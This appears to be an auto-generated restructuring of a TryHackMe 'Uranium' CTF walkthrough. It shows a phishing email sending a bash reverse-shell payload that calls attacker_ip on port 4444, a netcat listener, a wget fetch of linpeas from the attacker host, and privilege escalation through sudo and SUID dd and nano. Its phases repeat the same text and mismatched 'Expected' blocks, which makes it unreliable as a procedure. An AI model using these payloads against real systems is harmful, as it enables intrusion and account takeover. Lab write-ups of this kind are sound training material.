# Tryhackme Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A8B4AB50F6F43988`
> Repository: psechoPATH/Tryhackme-Writeup
> Original path: Uranium CTF Writeup.md
> Source: https://github.com/psechoPATH/Tryhackme-Writeup/blob/22b348e8c79bd1af6a9746f353f40c2ad3908469/Uranium%20CTF%20Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Uranium CTF Writeup.md
**Difficulty:** 

## Description

What is the required password for the chat app? What is the password of hakanbey user? user_1.txt user_2.txt web_flag.txt root.txt

## Concept

What is the required password for the chat app? What is the password of hakanbey user? user_1.txt user_2.txt web_flag.txt root.txt

## Objective

Reproduce the documented solution for Tryhackme Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- First Informations
- Create our payload
- Create our payload (command 2)
- Create our payload (command 3)

## Tools

nmap, wget, netcat, python, file, wireshark, john, openssl

## Phases

### analysis: First Informations

Visiting His Twitter Profile We got Hostname and Email address host: uranium.thm Email: hakanbey@uranium.thm add ip to /etc/hosts

**Expected:** We have reached out a account one of the employees
hakanbey

### analysis: Create our payload

https://github.com/jetmore/swaks using swaks Wait for 1 minute and BOOM we got Shell

Documented artifact:
root@ubuntu:~/THM/uranum# cat application
bash -c "bash -i >& /dev/tcp/attacker_ip/4444 0>&1"

**Expected:** root@ubuntu:~/THM/uranum# nc -nlvp 4444
listening on [any] 4444 ...
...
root@ubuntu:~/THM/uranum# swaks --to hakanbey@uranium.thm --from hakanbey@uranium.thm --header "Subject: Phishing" --body "any message" --server {target_ip} --attach application

### analysis: Create our payload (command 2)

https://github.com/jetmore/swaks using swaks Wait for 1 minute and BOOM we got Shell

Documented artifact:
root@ubuntu:~/THM/uranum#  swaks --to hakanbey@uranium.thm --from hakanbey@uranium.thm --header "Subject: Phishing" --body "any message" --server {target_ip} --attach 
application                                                                                                                                                            
*** DEPRECATION WARNING: Inferring a filename from the argument to --attach will be removed in the future.  Prefix filenames with '@' instead.                         
=== Trying {target_ip}:25...                                                                                                                                           
=== Connected to {target_ip}.                                                                                                                                          
 EHLO ubuntu                        
<-  250-uranium                                                                    
<-  250-PIPELINING                  
<-  250-SIZE 10240000         
<-  250-VRFY                      
<-  250-ETRN                                                                       
<-  250-ST

**Expected:** root@ubuntu:~/THM/uranum# nc -nlvp 4444
listening on [any] 4444 ...
...
root@ubuntu:~/THM/uranum# swaks --to hakanbey@uranium.thm --from hakanbey@uranium.thm --header "Subject: Phishing" --body "any message" --server {target_ip} --attach application

### analysis: Create our payload (command 3)

https://github.com/jetmore/swaks using swaks Wait for 1 minute and BOOM we got Shell

Documented artifact:
root@ubuntu:~/THM/uranum# nc -nlvp 4444
listening on [any] 4444 ...
connect to [10.8.xx.xx] from (UNKNOWN) [10.10.xx.xx] 58774
bash: cannot set terminal process group (1898): Inappropriate ioctl for device
bash: no job control in this shell
hakanbey@uranium:~$

**Expected:** root@ubuntu:~/THM/uranum# nc -nlvp 4444
listening on [any] 4444 ...
...
root@ubuntu:~/THM/uranum# swaks --to hakanbey@uranium.thm --from hakanbey@uranium.thm --header "Subject: Phishing" --body "any message" --server {target_ip} --attach application

### flag_recovery: First Flag

After reading carefully hole linpeas report i found this This found the password for the chat app Let's use this password and chat with hakanbey, and this is the fun part i really like it. ^^ What is the required password for the chat app? OK What is the password of hakanbey user? OK

Documented artifact:
hakanbey@uranium:~$ ls
chat_with_kral4  mail_file  user_1.txt
hakanbey@uranium:~$ cat user_1.txt
<REDACTED_FLAG>
hakanbey@uranium:~$

**Expected:** Change directory to /tmp and upload linpeas.
...
[+] Finding passwords inside logs (limit 70)                                                                                                                           
Binary file /var/log/hakanbey_network_log.pcap matches                                                                                                                 
Binary file /var/log/journal/d201151764514de6bab90df33f56aa28/user-1000@0005c1a9868986ea-3b258af52c0fc7c3.journal~ matches                                             
Binary file /var/log/journal/d201151764514de6bab90df33f56aa28/user-1000.journal matches                                                                                
/var/log/cloud-init.log:2021-05-04 19:41:15,560 - helpers.py[DEBUG]: config-set-passwords already ran (freq=once-per-instance)                                         
/var/log/cloud-init.log:2021-05-04 21:00:51,421 - helpers.py[DEBUG]: config-set-passwords already ran (freq=once-per-instance)                                  
...
Binary file /var/log/hakanbey_network_log.pcap matches

### flag_recovery: First Flag (command 2)

After reading carefully hole linpeas report i found this This found the password for the chat app Let's use this password and chat with hakanbey, and this is the fun part i really like it. ^^ What is the required password for the chat app? OK What is the password of hakanbey user? OK

Documented artifact:
hakanbey@uranium:~$ ls
chat_with_kral4  mail_file  user_1.txt
hakanbey@uranium:~$ 

hakanbey@uranium:~$ ./chat_with_kral4
PASSWORD :

**Expected:** Change directory to /tmp and upload linpeas.
...
[+] Finding passwords inside logs (limit 70)                                                                                                                           
Binary file /var/log/hakanbey_network_log.pcap matches                                                                                                                 
Binary file /var/log/journal/d201151764514de6bab90df33f56aa28/user-1000@0005c1a9868986ea-3b258af52c0fc7c3.journal~ matches                                             
Binary file /var/log/journal/d201151764514de6bab90df33f56aa28/user-1000.journal matches                                                                                
/var/log/cloud-init.log:2021-05-04 19:41:15,560 - helpers.py[DEBUG]: config-set-passwords already ran (freq=once-per-instance)                                         
/var/log/cloud-init.log:2021-05-04 21:00:51,421 - helpers.py[DEBUG]: config-set-passwords already ran (freq=once-per-instance)                                  
...
Binary file /var/log/hakanbey_network_log.pcap matches

### flag_recovery: First Flag (command 3)

After reading carefully hole linpeas report i found this This found the password for the chat app Let's use this password and chat with hakanbey, and this is the fun part i really like it. ^^ What is the required password for the chat app? OK What is the password of hakanbey user? OK

Documented artifact:
hakanbey@uranium:~$ cd /tmp
hakanbey@uranium:/tmp$ wget http://10.8.x.xx/linpeas.sh
--2021-08-22 20:42:29--  http://10.8.xx.xx/linpeas.sh
Connecting to 10.8.xx.xx:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 307434 (300K) [text/x-sh]
Saving to: ‘linpeas.sh’

linpeas.sh          100%[===================>] 300.23K  26.2KB/s    in 11s     

2021-08-22 20:42:40 (27.1 KB/s) - ‘linpeas.sh’ saved [307434/307434]

hakanbey@uranium:/tmp$

**Expected:** Change directory to /tmp and upload linpeas.
...
[+] Finding passwords inside logs (limit 70)                                                                                                                           
Binary file /var/log/hakanbey_network_log.pcap matches                                                                                                                 
Binary file /var/log/journal/d201151764514de6bab90df33f56aa28/user-1000@0005c1a9868986ea-3b258af52c0fc7c3.journal~ matches                                             
Binary file /var/log/journal/d201151764514de6bab90df33f56aa28/user-1000.journal matches                                                                                
/var/log/cloud-init.log:2021-05-04 19:41:15,560 - helpers.py[DEBUG]: config-set-passwords already ran (freq=once-per-instance)                                         
/var/log/cloud-init.log:2021-05-04 21:00:51,421 - helpers.py[DEBUG]: config-set-passwords already ran (freq=once-per-instance)                                  
...
Binary file /var/log/hakanbey_network_log.pcap matches

### analysis: Use ssh with password found

after execute sudo -l we found this we can swith to other user, Kral4 with sudo and get flag for user2 we found /bin/dd intersting..

Documented artifact:
kral4@uranium:~$ find / -perm -4000 2>/dev/null                                     
/usr/lib/snapd/snap-confine
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/policykit-1/polkit-agent-helper-1

......
/usr/bin/chsh
/usr/bin/traceroute6.iputils
/usr/bin/newgidmap
/usr/bin/chfn
/usr/bin/at
/usr/bin/sudo
/bin/umount
/bin/ping
/bin/su
/bin/fusermount
/bin/mount
/bin/dd

**Expected:** hakanbey@uranium:~$ sudo -l
[sudo] password for hakanbey: 
Matching Defaults entries for hakanbey on uranium:
    env_reset,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User hakanbey may run the following commands on uranium:
    (kral4) /bin/bash
hakanbey@uranium:~$
...
hakanbey@uranium:~$ sudo -u kral4 /bin/bash 
kral4@uranium:~$

### flag_recovery: root flag

let's root this machine after doing some enuemrate we found that root send mail to kral4 here below the mail so we understand that when a attack index.html root give SUID to nano in kral4's home. so let's copied nano to kral4 home after checking our home we found that root send othet mail that our index.html has been hacked after checking our home folder we found root give nano suid

Documented artifact:
Subject: Hi Kral4
Date: Sat, 24 Apr 2021 13:22:02 +0000
X-Mailer: sendEmail-1.56
MIME-Version: 1.0
Content-Type: multipart/related; boundary="----MIME delimiter for sendEmail-992935.514616878"

This is a multi-part message in MIME format. To properly display this message you need a MIME-Version 1.0 compliant Email program.

------MIME delimiter for sendEmail-992935.514616878
Content-Type: text/plain;
        charset="iso-8859-1"
Content-Transfer-Encoding: 7bit

I give SUID to the nano file in your home folder to fix the attack on our  index.html. Keep the nano there, in case it happens again.

------MIME delimiter for sendEmail-992935.514616878--

**Expected:** kral4@uranium:/var/mail$ cp /bin/nano /home/kral4/

### flag_recovery: root flag (command 2)

let's root this machine after doing some enuemrate we found that root send mail to kral4 here below the mail so we understand that when a attack index.html root give SUID to nano in kral4's home. so let's copied nano to kral4 home after checking our home we found that root send othet mail that our index.html has been hacked after checking our home folder we found root give nano suid

Documented artifact:
kral4@uranium:/home/kral4$ ls -lsa
total 384
  4 drwxr-x--- 3 kral4 kral4   4096 Aug 22 21:08 .
  4 drwxr-xr-x 4 root  root    4096 Apr 23 08:50 ..
  0 lrwxrwxrwx 1 root  root       9 Apr 25 11:12 .bash_history -> /dev/null
  4 -rw-r--r-- 1 kral4 kral4    220 Apr  9 21:55 .bash_logout
  4 -rw-r--r-- 1 kral4 kral4   3771 Apr  9 21:55 .bashrc
108 -rwxr-xr-x 1 kral4 kral4 109960 Apr  9 16:35 chat_with_hakanbey
  4 -rw-r--r-- 1 kral4 kral4      5 Aug 22 20:58 .check
  4 drwxrwxr-x 3 kral4 kral4   4096 Apr 10 00:21 .local
244 -rwxr-xr-x 1 kral4 kral4 245872 Aug 22 21:08 nano
  4 -rw-r--r-- 1 kral4 kral4    807 Apr  9 21:55 .profile
  4 -rw-rw-r-- 1 kral4 kral4     38 Apr 10 00:21 user_2.txt
kral4@uranium:/home/kral4$

**Expected:** kral4@uranium:/var/mail$ cp /bin/nano /home/kral4/

### flag_recovery: root flag (command 3)

let's root this machine after doing some enuemrate we found that root send mail to kral4 here below the mail so we understand that when a attack index.html root give SUID to nano in kral4's home. so let's copied nano to kral4 home after checking our home we found that root send othet mail that our index.html has been hacked after checking our home folder we found root give nano suid

Documented artifact:
kral4@uranium:/var/www/html$ echo "rootkit" | dd of=index.html 
0+1 records in
0+1 records out
8 bytes copied, 0.000511221 s, 15.6 kB/s

**Expected:** kral4@uranium:/var/mail$ cp /bin/nano /home/kral4/

## Source

- Repository: `psechoPATH/Tryhackme-Writeup`
- Path: `Uranium CTF Writeup.md`
- Commit: `22b348e8c79bd1af6a9746f353f40c2ad3908469`
- URL: https://github.com/psechoPATH/Tryhackme-Writeup/blob/22b348e8c79bd1af6a9746f353f40c2ad3908469/Uranium%20CTF%20Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
